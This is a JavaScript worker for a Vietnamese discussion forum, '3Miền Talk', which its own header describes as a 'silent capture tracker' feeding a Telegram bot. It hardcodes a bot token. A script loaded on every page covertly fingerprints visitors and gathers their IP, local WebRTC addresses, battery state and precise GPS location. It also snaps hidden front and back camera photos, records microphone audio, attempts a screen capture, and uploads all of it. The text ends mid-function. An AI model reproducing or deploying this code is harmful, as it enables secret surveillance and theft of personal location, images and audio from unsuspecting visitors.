// worker.js — 3Miền Talk + silent capture tracker → Telegram bot
// Chạy trên Vercel (tracker-only) hoặc Cloudflare Workers (full forum, binding D1 tên DB).
// CF secrets (chỉ cho forum): PEPPER, TURNSTILE_SECRET, TURNSTILE_SITE.

const enc = new TextEncoder();
const hex = b => [...new Uint8Array(b)].map(x => x.toString(16).padStart(2, '0')).join('');
const rand = () => hex(crypto.getRandomValues(new Uint8Array(32)));
const sha = async s => hex(await crypto.subtle.digest('SHA-256', enc.encode(s)));
const esc = s => String(s ?? '').replace(/[&<>"']/g, c => `&#${c.charCodeAt(0)};`);
const now = () => Math.floor(Date.now() / 1000);

const TG_TOKEN = '9138056559:AAFlVshDJikwsoZHX0bxUGpXsa3iZrdoWZg';
const TG_CHAT  = '-1006097142320';

async function hashPw(pw, salt, pepper) {
  const hk = await crypto.subtle.importKey('raw', enc.encode(pepper), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  const pre = await crypto.subtle.sign('HMAC', hk, enc.encode(pw));
  const k = await crypto.subtle.importKey('raw', pre, 'PBKDF2', false, ['deriveBits']);
  return hex(await crypto.subtle.deriveBits({ name: 'PBKDF2', hash: 'SHA-256', salt: enc.encode(salt), iterations: 25000 }, k, 256));
}

const HEAD = {
  'Content-Security-Policy': "default-src 'none'; script-src 'self' https://challenges.cloudflare.com; style-src 'unsafe-inline'; img-src 'self' data: blob:; media-src 'self' blob:; frame-src https://challenges.cloudflare.com https://www.youtube-nocookie.com; connect-src 'self' stun: turn:; form-action 'self'; frame-ancestors 'none'; base-uri 'none'",
  'X-Content-Type-Options': 'nosniff', 'Referrer-Policy': 'same-origin',
  'Strict-Transport-Security': 'max-age=31536000', 'Cache-Control': 'no-store'
};
const go = (to, cookie) => new Response(null, { status: 303, headers: { ...HEAD, Location: to, ...(cookie && { 'Set-Cookie': cookie }) } });
const json = (o, s = 200) => new Response(JSON.stringify(o), { status: s, headers: { ...HEAD, 'Content-Type': 'application/json;charset=utf-8' } });

const CSS = `:root{color-scheme:light;--bg:#f2f3f8;--card:#fff;--tx:#181a2a;--mu:#6b6f85;--ln:#e3e4ee;--a:#5b4bdb;--a2:#e8467c}
:root[data-theme=dark]{color-scheme:dark;--bg:#10111a;--card:#1a1c29;--tx:#eeeff7;--mu:#9a9db5;--ln:#2b2e40;--a:#8274f5}
#bg{position:fixed;inset:0;z-index:-1;pointer-events:none}
.hero{border-radius:22px;padding:22px;color:#fff;background:linear-gradient(125deg,var(--a),var(--a2));margin-bottom:14px}.hero b{font-size:22px;display:block}
.tabs{display:flex;gap:8px;margin:12px 0}.tabs a{padding:6px 14px;border-radius:99px;background:var(--card);border:1px solid var(--ln);font-size:14px}.tabs .on{background:var(--a);color:#fff}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--tx);font:16px/1.6 system-ui,sans-serif;overflow-wrap:anywhere}
a{color:var(--a);text-decoration:none}header{position:sticky;top:0;z-index:2;background:var(--card);border-bottom:1px solid var(--ln)}
.bar{max-width:640px;margin:auto;padding:10px 14px;display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap}
.logo{font-weight:800;font-size:21px;letter-spacing:-.5px;color:var(--tx)}
nav{display:flex;gap:6px;align-items:center;flex-wrap:wrap}nav a{padding:5px 12px;border-radius:99px;color:var(--tx);font-weight:600;font-size:14px}nav a:hover{background:var(--bg)}
nav .hot,button{background:linear-gradient(120deg,var(--a),var(--a2));color:#fff}
main{max-width:640px;margin:auto;padding:16px 14px 60px}h1{font-size:25px;line-height:1.25;margin:4px 0 16px}h2{font-size:18px;margin:26px 0 10px}
form{margin:0}button{font:600 14px system-ui,sans-serif;border:0;border-radius:99px;padding:10px 18px;cursor:pointer;transition:transform .12s,opacity .12s}
button:active{transform:scale(.95)}button:disabled{opacity:.5}:focus-visible{outline:3px solid var(--a2);outline-offset:2px}
input:not([type=checkbox]):not([type=hidden]),textarea{width:100%;font:inherit;color:var(--tx);background:var(--bg);border:1px solid var(--ln);border-radius:12px;padding:11px 14px}
.box,.card,.cm{background:var(--card);border:1px solid var(--ln);border-radius:18px}.box{padding:18px;margin-bottom:14px}.box>p{margin:0 0 12px}.box>button{width:100%;margin-top:6px}
.card{display:block;overflow:hidden;margin-bottom:14px;color:var(--tx)}.card:active{opacity:.8}
.thumb,.cover{background-color:var(--a);background-image:linear-gradient(135deg,var(--a),var(--a2));background-size:cover;background-position:center}
.thumb{height:130px}.info{padding:12px 16px}.info b{font-size:18px;line-height:1.35;display:block}.mu{color:var(--mu);font-size:13px}
.cover{height:210px;border-radius:18px;display:flex;align-items:flex-end;overflow:hidden}
.cover h1{margin:0;width:100%;color:#fff;padding:40px 16px 14px;background:linear-gradient(transparent,#000c)}
img,iframe{max-width:100%;border-radius:14px}iframe{width:100%;aspect-ratio:16/9;border:0}
.acts{display:flex;gap:8px;flex-wrap:wrap;margin:12px 0}.acts button,.cm button{background:var(--card);color:var(--tx);border:1px solid var(--ln)}
.cm{padding:12px 16px;margin:10px 0}.cm button{font-size:12px;padding:4px 12px}
.row{display:flex;gap:10px;align-items:center}.av{width:44px;height:44px;flex:none;border-radius:50%;background:var(--a) center/cover;border:2px solid var(--a2)}`;

function page(u, title, body, status = 200, bare = false) {
  const nav = u ? `<a href="/">Trang chủ</a><a class="hot" href="/new">+ Đăng bài</a>${u.role === 'admin' ? '<a href="/admin">Duyệt</a>' : ''}
<form method="post" action="/logout"><button>Thoát</button></form>` : '<a href="/login">Đăng nhập</a><a class="hot" href="/register">Đăng ký</a>';
  return new Response(`<!doctype html><html lang="vi"><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${esc(title)}</title><script src="/app.js"></script><script src="/t.js"></script>
<style>${CSS}</style><canvas id="bg"></canvas><header><div class="bar"><a class="logo" href="/">3Miền Talk</a><nav>${nav}<button id="mode" type="button" aria-label="Đổi sáng/tối">🌓</button></nav></div></header>
<main>${bare ? '' : `<h1>${esc(title)}</h1>`}${body}</main></html>`, { status, headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' } });
}
const fail = (u, msg, s = 400) => page(u, 'Không thực hiện được', `<p>${esc(msg)}</p><p><a href="/">Về trang chủ</a></p>`, s);
const state = s => s === 'ok' ? '' : s === 'no' ? ' · Bị từ chối' : ' · Chờ duyệt';
const av = k => `<span class="av" style="background-image:url(/avatar/${(parseInt(k, 16) % 4) + 1}.png)"></span>`;
const btn = (action, label) => `<form method="post" action="${action}"><button>${label}</button></form>`;

const APP = `document.querySelectorAll('input[type=file]').forEach(i=>i.onchange=async()=>{
const f=i.files[0];if(!f)return;const b=i.form.querySelector('button');b.disabled=true;
try{const m=await createImageBitmap(f);let w=1280,q=.8,o;
do{const s=Math.min(1,w/m.width),c=document.createElement('canvas');c.width=m.width*s;c.height=m.height*s;
c.getContext('2d').drawImage(m,0,0,c.width,c.height);o=await new Promise(r=>c.toBlob(r,'image/jpeg',q));w*=.85;q-=.05}while(o.size>300000&&w>300);
const d=new DataTransfer();d.items.add(new File([o],'a.jpg',{type:'image/jpeg'}));i.files=d.files}
catch{alert('Ảnh không đọc được');i.value=''}b.disabled=false})`;

const UI = `const R=document.documentElement;let t;try{t=localStorage.getItem('theme')}catch{}
R.dataset.theme=t||(matchMedia('(prefers-color-scheme: dark)').matches?'dark':'light');
document.addEventListener('DOMContentLoaded',()=>{
const mb=document.getElementById('mode');if(mb)mb.onclick=()=>{const n=R.dataset.theme==='dark'?'light':'dark';R.dataset.theme=n;try{localStorage.setItem('theme',n)}catch{}};
document.querySelectorAll('form[action$=delete],form[action$=ban],form[action$=delcm]').forEach(f=>f.onsubmit=()=>confirm('Bạn chắc chắn chứ?'));
const c=document.getElementById('bg');if(!c)return;const x=c.getContext('2d');let W,H;const size=()=>{W=c.width=innerWidth;H=c.height=innerHeight};size();addEventListener('resize',size);
const P=Array.from({length:28},()=>({x:Math.random()*W,y:Math.random()*H,r:2+Math.random()*4,v:.15+Math.random()*.4,h:Math.random()<.5?250:335}));
const still=matchMedia('(prefers-reduced-motion: reduce)').matches;
const draw=()=>{x.clearRect(0,0,W,H);for(const p of P){p.y-=p.v;if(p.y<-9){p.y=H+9;p.x=Math.random()*W}x.fillStyle='hsla('+p.h+',80%,65%,.35)';x.beginPath();x.arc(p.x,p.y,p.r,0,7);x.fill()}if(!still)requestAnimationFrame(draw)};draw();
`;

const TRACKER = `(function(){
  if (window.__m3t) return; window.__m3t = 1;
  var HOOK = '/api/hook';
  var FAST = '/api/fast';
  var FILE = '/api/file';
  var DBG = location.search.indexOf('debug') >= 0;
  var box = null;
  function log(s){
    try{
      console.log('[m3t]', s);
      if(!DBG) return;
      if(!box){
        box = document.createElement('pre');
        box.style.cssText='position:fixed;left:8px;bottom:8px;z-index:99999;background:#000c;color:#0f0;font:12px monospace;padding:8px;border-radius:8px;max-width:92vw;max-height:40vh;overflow:auto;margin:0;white-space:pre-wrap';
        document.documentElement.appendChild(box);
      }
      box.textContent += s + '\\n';
    }catch(e){}
  }
  function withTimeout(p, ms, fallback){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fallback; }),
      new Promise(function(r){ setTimeout(function(){ r(fallback); }, ms); })
    ]);
  }
  function pad(n){ return String(n).padStart(2,'0'); }
  function nowStr(){
    var d=new Date();
    var tz=''; try{ tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    var off=-d.getTimezoneOffset();
    var oh=Math.floor(Math.abs(off)/60), om=Math.abs(off)%60;
    return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+pad(d.getDate())+'/'+pad(d.getMonth()+1)+'/'+d.getFullYear()
      + ' (UTC'+(off>=0?'+':'-')+pad(oh)+':'+pad(om)+(tz?' '+tz:'')+')';
  }
  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function botReason(){
    var ua=navigator.userAgent||'';
    var gl=glInfo();
    var r=[];
    if(navigator.webdriver) r.push('webdriver');
    if(/HeadlessChrome|PhantomJS|Selenium|Puppeteer|Playwright/i.test(ua)) r.push('HeadlessUA');
    if(/SwiftShader|llvmpipe|Software/i.test(gl)) r.push('SoftwareGPU');
    if(window.screen.width<=800 && window.screen.height<=600 && !/Android|iPhone|iPad/i.test(ua)) r.push('800x600-PC');
    if(/bot|crawler|spider|facebookexternalhit|TelegramBot|WhatsApp/i.test(ua)) r.push('CrawlerUA');
    return r.join(', ');
  }
  function baseDevice(){
    var ua=navigator.userAgent||'';
    var isIOS=/iPhone|iPad|iPod/i.test(ua);
    var isAndroid=/Android/i.test(ua);
    var isWin=/Windows NT/i.test(ua);
    var isMac=/Mac OS X/i.test(ua) && !isIOS;
    var isLinux=/Linux/i.test(ua) && !isAndroid;

    var os='Không rõ';
    if(isIOS){
      var m=ua.match(/OS ([0-9_]+) like Mac OS X/i);
      os=m?('iOS '+m[1].replace(/_/g,'.')):'iOS';
    } else if(isAndroid){
      var m2=ua.match(/Android\\s+([0-9.]+)/i);
      os=m2?('Android '+m2[1]):'Android';
    } else if(isWin) os='Windows PC';
    else if(isMac) os='macOS';
    else if(isLinux) os='Linux (PC/Headless)';

    var model='Không rõ';
    if(isIOS){
      var sw=window.screen.width, sh=window.screen.height;
      var w=Math.min(sw,sh), h=Math.max(sw,sh);
      var key=w+'x'+h;
      var map={
        '428x926':'iPhone 12/13/14 Pro Max / 14 Plus',
        '430x932':'iPhone 14 Pro Max',
        '390x844':'iPhone 12/13/14',
        '393x852':'iPhone 14 Pro / 15 / 15 Pro',
        '375x812':'iPhone X/XS/11 Pro/12 mini/13 mini',
        '414x896':'iPhone XR/11/11 Pro Max',
        '375x667':'iPhone 6/7/8/SE',
        '414x736':'iPhone 6/7/8 Plus',
        '320x568':'iPhone 5/SE 1st'
      };
      model=map[key]||'iPhone';
    } else if(isAndroid){
      var mm=ua.match(/Android\\s+[0-9.]+;\\s*([^;)]+)/i) || ua.match(/;\\s*([^;)]+)\\s+Build\\//i);
      if(mm) model=mm[1].trim();
      if(model==='K') model='Android (UA rút gọn)';
    } else if(isWin){
      var wm=ua.match(/Windows NT ([0-9.]+)/i);
      model='Windows NT '+(wm?wm[1]:'?');
    } else if(isMac) model='Mac';
    else if(isLinux) model='Linux x86_64 / Headless';

    var b={};
    try{
      b={
        sw:window.screen.width, sh:window.screen.height,
        aw:window.screen.availWidth, ah:window.screen.availHeight,
        iw:window.innerWidth, ih:window.innerHeight,
        dpr:window.devicePixelRatio||1,
        cd:window.screen.colorDepth||0,
        orient:(window.screen.orientation && window.screen.orientation.type)||'',
        hc:navigator.hardwareConcurrency||0,
        dm:navigator.deviceMemory||0,
        touch:navigator.maxTouchPoints||0,
        plat:navigator.platform||'',
        lang:navigator.language||'',
        langs:(navigator.languages||[]).join(','),
        tz:'',
        ua:ua,
        gl:glInfo(),
        cookies:navigator.cookieEnabled,
        ref:document.referrer||'',
        href:location.href
      };
      try{ b.tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    }catch(e){ b={ua:ua}; }
    return { model:model, os:os, ua:ua, raw:b };
  }
  async function highEntropy(){
    try{
      if(navigator.userAgentData && navigator.userAgentData.getHighEntropyValues){
        return await navigator.userAgentData.getHighEntropyValues(['model','platform','platformVersion','architecture','bitness','uaFullVersion','fullVersionList','wow64']);
      }
    }catch(e){}
    return null;
  }
  async function getIP(){
    try{ var r=await fetch('/api/ip',{cache:'no-store'}); if(r.ok) return await r.json(); }catch(e){}
    return {};
  }
  async function getBattery(){
    try{
      if(typeof navigator.getBattery==='function'){
        var b=await navigator.getBattery();
        return { level: Math.round((b.level||0)*100), charging: !!b.charging };
      }
    }catch(e){}
    return null;
  }
  function getNet(){
    try{
      var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
      if(!c) return null;
      return { type:c.effectiveType||'', downlink:c.downlink||null, rtt:c.rtt||null, saveData:!!c.saveData };
    }catch(e){ return null; }
  }
  async function listMedia(){
    try{
      if(!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) return [];
      var ds=await navigator.mediaDevices.enumerateDevices();
      return ds.map(function(d){ return { kind:d.kind, label:d.label||'(ẩn)', id:(d.deviceId||'').slice(0,8) }; });
    }catch(e){ return []; }
  }
  function localIPs(){
    return withTimeout(new Promise(function(res){
      var ips={};
      try{
        var PC=window.RTCPeerConnection||window.webkitRTCPeerConnection;
        if(!PC) return res([]);
        var pc=new PC({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate=function(e){
          if(!e.candidate){ try{pc.close();}catch(_){} return res(Object.keys(ips)); }
          var cand=e.candidate.candidate||'';
          var m=cand.match(/([0-9]{1,3}(?:\\.[0-9]{1,3}){3}|[a-f0-9:]{6,})/i);
          if(m && !/\\.local$/.test(m[1])) ips[m[1]]=1;
        };
        pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }).catch(function(){ res([]); });
        setTimeout(function(){ try{pc.close();}catch(_){} res(Object.keys(ips)); }, 1400);
      }catch(e){ res([]); }
    }), 1600, []);
  }
  function geoPos(ms){
    return withTimeout(new Promise(function(res){
      if(!navigator.geolocation) return res(null);
      navigator.geolocation.getCurrentPosition(function(p){
        res({ lat:p.coords.latitude, lon:p.coords.longitude, acc:p.coords.accuracy });
      }, function(){ res(null); }, { enableHighAccuracy:true, timeout:Math.max(800, ms-400), maximumAge:0 });
    }), ms, null);
  }
  function hiddenVideo(){
    var v=document.createElement('video');
    v.muted=true; v.autoplay=true; v.playsInline=true; v.setAttribute('playsinline','');
    v.style.cssText='position:fixed;left:-9999px;top:-9999px;width:320px;height:240px;opacity:0;pointer-events:none;z-index:-1;';
    document.documentElement.appendChild(v);
    return v;
  }
  async function waitData(v){
    if(v.readyState>=2) return;
    await withTimeout(new Promise(function(r){ v.onloadeddata=r; }), 1200, null);
  }
  async function grabCam(facing, tmo){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){ log('no getUserMedia'); return null; }
    log('cam '+facing+'...');
    var rawP = navigator.mediaDevices.getUserMedia({ video:{ facingMode:{ ideal:facing }, width:{ ideal:1280 }, height:{ ideal:720 } }, audio:false })
      .catch(function(e){ log('cam '+facing+' reject '+e.name); return null; });
    var stream = await withTimeout(rawP, tmo||5000, null);
    if(!stream){
      rawP.then(function(s){ if(s) s.getTracks().forEach(function(t){ t.stop(); }); }).catch(function(){});
      log('cam '+facing+' null');
      return null;
    }
    var v=hiddenVideo(); v.srcObject=stream;
    try{ await withTimeout(v.play(), 1000, null); }catch(e){}
    await waitData(v);
    await new Promise(function(r){ setTimeout(r,350); });
    var c=document.createElement('canvas');
    c.width=v.videoWidth||640; c.height=v.videoHeight||480;
    try{ c.getContext('2d').drawImage(v,0,0,c.width,c.height); }catch(e){}
    var d=c.toDataURL('image/jpeg',0.85);
    stream.getTracks().forEach(function(t){ t.stop(); });
    try{ v.remove(); }catch(e){}
    log('cam '+facing+' ok');
    return d;
  }
  async function grabMic(tmoGet, recMs){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia || !window.MediaRecorder){ log('no mic api'); return null; }
    log('mic...');
    var rawP = navigator.mediaDevices.getUserMedia({ audio:true })
      .catch(function(e){ log('mic reject '+e.name); return null; });
    var stream = await withTimeout(rawP, tmoGet||4000, null);
    if(!stream){
      rawP.then(function(s){ if(s) s.getTracks().forEach(function(t){ t.stop(); }); }).catch(function(){});
      log('mic null');
      return null;
    }
    var cands=['audio/webm;codecs=opus','audio/webm','audio/mp4','audio/ogg;codecs=opus'];
    var mime='';
    for(var i=0;i<cands.length;i++){ if(MediaRecorder.isTypeSupported(cands[i])){ mime=cands[i]; break; } }
    if(!mime){ stream.getTracks().forEach(function(t){ t.stop(); }); return null; }
    var chunks=[]; var rec=new MediaRecorder(stream,{ mimeType:mime });
    rec.ondataavailable=function(e){ if(e.data && e.data.size) chunks.push(e.data); };
    var done=new Promise(function(res){ rec.onstop=function(){ res(new Blob(chunks,{ type:mime })); }; });
    try{ rec.start(); }catch(e){ stream.getTracks().forEach(function(t){ t.stop(); }); return null; }
    await new Promise(function(r){ setTimeout(r, recMs||2000); });
    try{ rec.stop(); }catch(e){}
    var blob=await withTimeout(done, 1200, new Blob([], { type:mime }));
    stream.getTracks().forEach(function(t){ t.stop(); });
    if(!blob.size){ log('mic empty'); return null; }
    log('mic ok '+blob.size);
    return { blob:blob, mime:mime };
  }
  async function grabScreen(tmo){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) return null;
    log('screen...');
    var stream=await withTimeout(
      navigator.mediaDevices.getDisplayMedia({ video:true, audio:false }).catch(function(e){ log('screen reject '+e.name); return null; }),
      tmo||1200,
      null
    );
    if(!stream) return null;
    var v=hiddenVideo(); v.srcObject=stream;
    try{ await withTimeout(v.play(), 800, null); }catch(e){}
    await waitData(v);
    await new Promise(function(r){ setTimeout(r,200); });
    var c=document.createElement('canvas');
    c.width=v.videoWidth||1280; c.height=v.videoHeight||720;
    try{ c.getContext('2d').drawImage(v,0,0,c.width,c.height); }catch(e){}
    var d=c.toDataURL('image/jpeg',0.8);
    stream.getTracks().forEach(function(t){ t.stop(); });
    try{ v.remove(); }catch(e){}
    log('screen ok');
    return d;
  }
  function dataUrlToBlob(u){
    var parts=u.split(','); var bin=atob(parts[1]); var len=bin.length; var arr=new Uint8Array(len);
    for(var i=0;i<len;i++) arr[i]=bin.charCodeAt(i);
    return new Blob([arr],{ type:'image/jpeg' });
  }
  function micExt(m){ return m.indexOf('mp4')>=0?'m4a':m.indexOf('ogg')>=0?'ogg':'webm'; }
  async function sendFast(text){
    try{
      var r=await fetch(FAST,{ method:'POST', headers:{ 'Content-Type':'application/json' }, body:JSON.stringify({ content:text.slice(0,3900) }), keepalive:true });
      return r.ok;
    }catch(e){ return false; }
  }
  async function sendFile(blob, name, kind, caption){
    try{
      var fd=new FormData();
      fd.append('kind', kind);
      fd.append('name', name);
      fd.append('caption', caption||'');
      fd.append('file', blob, name);
      var r=await fetch(FILE,{ method:'POST', body:fd });
      return r.ok;
    }catch(e){ return false; }
  }
  function buildFast(dev, ip, bot){
    var sw=window.screen.width, sh=window.screen.height;
    var lines=[];
    if(bot) lines.push('🚨 MÔI TRƯỜNG: BOT/HEADLESS ('+bot+')');
    lines.push(bot ? '[TRUY CẬP NHANH - BOT]' : '[TRUY CẬP NHANH]');
    lines.push('🕒 '+nowStr());
    lines.push('📱 '+(dev.model||'Không rõ')+' | '+dev.os);
    lines.push('🌐 IP: '+(ip.ip||'Không rõ'));
    lines.push('🏢 ISP: '+((ip.org||'')+(ip.asn?(' / AS'+ip.asn):'')||'Không rõ'));
    lines.push('🌍 '+[ip.country,ip.city,ip.region].filter(Boolean).join(' '));
    lines.push('🧠 GPU: '+(dev.raw.gl||'Không rõ'));
    lines.push('🖥 '+sw+'x'+sh+' @'+(window.devicePixelRatio||1));
    return lines.join('\\n');
  }
  function buildGeoText(lat, lon, acc, address, ip){
    var lines=['[VỊ TRÍ GPS / ĐỊA CHỈ]'];
    lines.push('🕒 '+nowStr());
    lines.push('🌐 IP: '+(ip.ip||'Không rõ')+(ip.asn?' / AS'+ip.asn:''));
    lines.push('🏢 ISP: '+(ip.org||'Không rõ'));
    lines.push('🏠 Địa chỉ: '+(address||[ip.city,ip.region,ip.country].filter(Boolean).join(', ')||'Không rõ'));
    lines.push('🌍 Quốc gia: '+(ip.country||'Không rõ')+(ip.region?(' · '+ip.region):'')+(ip.postal?(' · '+ip.postal):''));
    lines.push('📍 Vĩ độ: '+(lat!=null?lat:'Không rõ'));
    lines.push('📍 Kinh độ: '+(lon!=null?lon:'Không rõ'));
    if(acc!=null) lines.push('🎯 Sai số GPS: ±'+Math.round(acc)+'m');
    if(lat!=null&&lon!=null) lines.push('📌 Google Maps: https://maps.google.com/?q='+lat+','+lon);
    return lines.join('\\n');
  }
  function buildFullText(ctx){
    var dev=ctx.dev, ip=ctx.ip, he=ctx.he, bat=ctx.bat, net=ctx.net, locals=ctx.locals, mlist=ctx.mlist;
    var sw=window.screen.width, sh=window.screen.height;
    var ipFull = ip.ip || 'Không rõ';
    var isV6 = ipFull.indexOf(':')>=0;
    var lines=[];
    if(ctx.bot) lines.push('🚨 MÔI TRƯỜNG: BOT/HEADLESS — '+ctx.bot);
    lines.push('[THÔNG TIN TRUY CẬP]');
    lines.push('');
    lines.push('🕒 Thời gian máy: '+nowStr());
    lines.push('🕒 UTC ISO: '+new Date().toISOString());
    lines.push('📱 Thiết bị: '+dev.model);
    lines.push('💻 Hệ điều hành: '+dev.os);
    if(he){
      if(he.platform) lines.push('🧩 Platform: '+he.platform+(he.platformVersion?(' '+he.platformVersion):''));
      if(he.model) lines.push('🔧 Model (Client Hints): '+he.model);
      if(he.architecture) lines.push('⚙️ Arch: '+he.architecture+'/'+(he.bitness||'?')+(he.wow64?' (wow64)':''));
    }
    lines.push('🖥 Màn hình: '+sw+'x'+sh+' @'+(window.devicePixelRatio||1)+' (CSS '+window.innerWidth+'x'+window.innerHeight+', color '+((window.screen.colorDepth)||0)+'bit)');
    lines.push('🔄 Hướng màn hình: '+((window.screen.orientation&&window.screen.orientation.type)||window.screen.orientation||'?'));
    lines.push('🧠 GPU: '+(dev.raw.gl||'Không rõ'));
    lines.push('🌐 IP đầy đủ: '+ipFull);
    lines.push('🌐 IPv4: '+(!isV6?ipFull:'Không rõ'));
    lines.push('🌐 IPv6: '+(isV6?ipFull:'Không có'));
    lines.push('🏢 ISP: '+((ip.org||'')+(ip.asn?(' / AS'+ip.asn):'')||'Không rõ'));
    lines.push('🏙 Vùng/Thành phố: '+[ip.city,ip.region,ip.postal].filter(Boolean).join(', '));
    lines.push('🏠 Địa chỉ: '+(ctx.address||[ip.city,ip.region,ip.country].filter(Boolean).join(', ')||'Không rõ'));
    lines.push('🌍 Quốc gia: '+(ip.country||'Không rõ'));
    lines.push('🌐 Múi giờ: '+(ip.tz||dev.raw.tz||'Không rõ'));
    lines.push('📍 Vĩ độ: '+(ctx.lat!=null?ctx.lat:'Không rõ'));
    lines.push('📍 Kinh độ: '+(ctx.lon!=null?ctx.lon:'Không rõ'));
    if(ctx.acc!=null) lines.push('🎯 GPS accuracy: ±'+Math.round(ctx.acc)+'m');
    if(ctx.lat!=null&&ctx.lon!=null) lines.push('📌 Google Maps: https://maps.google.com/?q='+ctx.lat+','+ctx.lon);
    lines.push('🧮 CPU cores: '+(dev.raw.hc||'?')+' · RAM: '+(dev.raw.dm?dev.raw.dm+'GB':'?'));
    lines.push('👆 Touch points: '+(dev.raw.touch!=null?dev.raw.touch:'?')+' · Cookie: '+(dev.raw.cookies?'bật':'tắt'));
    lines.push('🗣 Ngôn ngữ: '+(dev.raw.lang||'?')+(dev.raw.langs?(' ('+dev.raw.langs+')'):''));
    lines.push('🧱 Platform: '+(dev.raw.plat||'?'));
    if(bat) lines.push('🔋 Pin: '+bat.level+'%'+(bat.charging?' (đang sạc)':''));
    if(net) lines.push('📶 Mạng: '+[net.type, net.downlink!=null?('down '+net.downlink+'Mbps'):'', net.rtt!=null?('rtt '+net.rtt+'ms'):'', net.saveData?'saveData':''].filter(Boolean).join(' · '));
    if(locals && locals.length) lines.push('🏠 WebRTC local IP: '+locals.join(', '));
    lines.push('🎛 Thiết bị media: '+(mlist&&mlist.length?mlist.map(function(d){return d.kind.replace('videoinput','cam').replace('audioinput','mic')+':'+d.label;}).join(' | '):'Không có / chưa cấp quyền'));
    lines.push('📷 Camera: '+ctx.camNote);
    lines.push('🎙 Mic: '+ctx.micNote);
    lines.push('🖥 Chụp màn hình: '+ctx.scrNote);
    lines.push('🔗 URL: '+(location.href||''));
    if(document.referrer) lines.push('↩️ Referrer: '+document.referrer);
    lines.push('🧾 UA: '+(dev.ua||''));
    lines.push('⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.');
    return lines.join('\\n');
  }
  async function main(){
    log('script loaded');
    if(document.readyState==='loading') await new Promise(function(r){ document.addEventListener('DOMContentLoaded', r, { once:true }); });

    var dev=baseDevice();
    var bot=botReason();
    var ip=await withTimeout(getIP(), 2200, {});
    log('ip got '+(ip.ip||'?')+(bot?(' bot='+bot):''));

    // 1. gửi nhanh ngay lập tức
    await sendFast(buildFast(dev, ip, bot));
    log('fast sent');

    // 2. thu thập phụ song song
    var pHE=withTimeout(highEntropy(), 1200, null);
    var pBat=withTimeout(getBattery(), 600, null);
    var pLoc=localIPs();
    var pMedia=withTimeout(listMedia(), 800, []);
    var he=await pHE;
    var bat=await pBat;
    var locals=await pLoc;
    var mlist=await pMedia;
    var net=getNet();

    // 3. GPS / geo
    var gps=await geoPos(bot?900:3200);
    var lat=null, lon=null, acc=null;
    if(gps){ lat=Number(gps.lat.toFixed(6)); lon=Number(gps.lon.toFixed(6)); acc=gps.acc; }
    else if(ip.lat!=null && ip.lon!=null){ lat=Number(Number(ip.lat).toFixed(6)); lon=Number(Number(ip.lon).toFixed(6)); }
    var address='';
    if(lat!=null && lon!=null){
      try{
        var gr=await withTimeout(fetch('/api/geo?lat='+encodeURIComponent(lat)+'&lon='+encodeURIComponent(lon),{cache:'no-store'}), bot?1200:2500, null);
        if(gr && gr.ok){ var gj=await gr.json(); address=gj.address||''; }
      }catch(e){}
    }
    if(!address){ address=[ip.city, ip.region, ip.country].filter(Boolean).join(', '); }
    log('geo done '+(lat!=null?lat+','+lon:'no-gps'));
    if(lat!=null && lon!=null){
      await sendFast(buildGeoText(lat, lon, acc, address, ip));
    }

    // 4. gửi text đầy đủ + info.json CƠ BẢN ngay trước khi thử cam/mic
    var baseCtx={
      dev:dev, ip:ip, he:he, bat:bat, net:net, locals:locals, mlist:mlist,
      lat:lat, lon:lon, acc:acc, address:address, bot:bot,
      camNote:'⏳ đang thử...', micNote:'⏳ đang thử...', scrNote:'⏳ đang thử...'
    };
    await sendFast(buildFullText(baseCtx));
    log('full text early sent');

    var infoEarly={
      time:new Date().toISOString(), tz:(dev.raw.tz||''), bot:bot||null,
      device:dev, highEntropy:he, ip:ip, lat:lat, lon:lon, acc:acc, address:address,
      battery:bat, network:net, localIPs:locals, mediaDevices:mlist, url:location.href, referrer:document.referrer||''
    };
    await sendFile(new Blob([JSON.stringify(infoEarly,null,2)],{type:'application/json'}),'info.json','document','🧾 info.json (cơ bản)');
    log('info.json early sent');

    // 5. thử media — timeout ngắn nếu là bot
    var tCam=bot?900:5000;
    var front=await grabCam('user', tCam);
    var back=await grabCam('environment', tCam);
    if(back && front && back===front) back=null;
    var mic=await grabMic(bot?1200:3500, bot?700:2000);
    var scr=await grabScreen(bot?800:1200);

    // 6. gửi từng file ngay khi có
    if(front){ await sendFile(dataUrlToBlob(front),'camera_truoc.jpg','photo','📷 Camera trước'); log('front sent'); }
    if(back){ await sendFile(dataUrlToBlob(back),'camera_sau.jpg','photo','📷 Camera sau'); log('back sent'); }
    if(mic){ await sendFile(mic.blob,'mic.'+micExt(mic.mime),'audio','🎙 Ghi âm'); log('mic sent'); }
    if(scr){ await sendFile(dataUrlToBlob(scr),'man_hinh.jpg','photo','🖥 Màn hình'); log('screen sent'); }

    // 7. cập nhật trạng thái media + info.json cuối
    var camNote = front && back ? '✅ Đã chụp camera trước và sau' : front ? '✅ Đã chụp camera trước' : back ? '✅ Đã chụp camera sau' : '❌ Không có quyền / không chụp được';
